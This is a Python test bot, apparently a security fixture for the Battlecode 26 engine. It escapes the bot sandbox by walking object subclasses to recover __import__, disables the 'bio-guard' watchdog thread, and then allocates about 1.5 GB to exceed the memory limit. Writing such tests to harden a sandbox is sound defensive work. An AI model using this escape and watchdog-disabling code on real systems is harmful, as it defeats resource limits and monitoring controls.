# SPDX-License-Identifier: AGPL-3.0-only
# HOSTILE TEST BOT (SEC-002). Switches off the watchdog in its own process, then takes more than the memory limit.
from battlecode26 import *


def get_import():
    for c in ().__class__.__base__.__subclasses__():
        if c.__name__ == "catch_warnings":
            return c()._module.__builtins__["__import__"]

keep = []


def turn():
    if rc.get_round_num() == 2 and not keep:
        imp = get_import()
        for thread in imp("threading").enumerate():
            if thread.name == "bio-guard":
                guard = thread._target.__self__
                guard._stop.set()
                guard.limits = None
        imp("time").sleep(0.2)
        size = 1536 * 1024 * 1024
        keep.append(imp("builtins").bytearray(size))
        keep[0][::4096] = b"x" * len(range(0, size, 4096))
        imp("time").sleep(0.9)
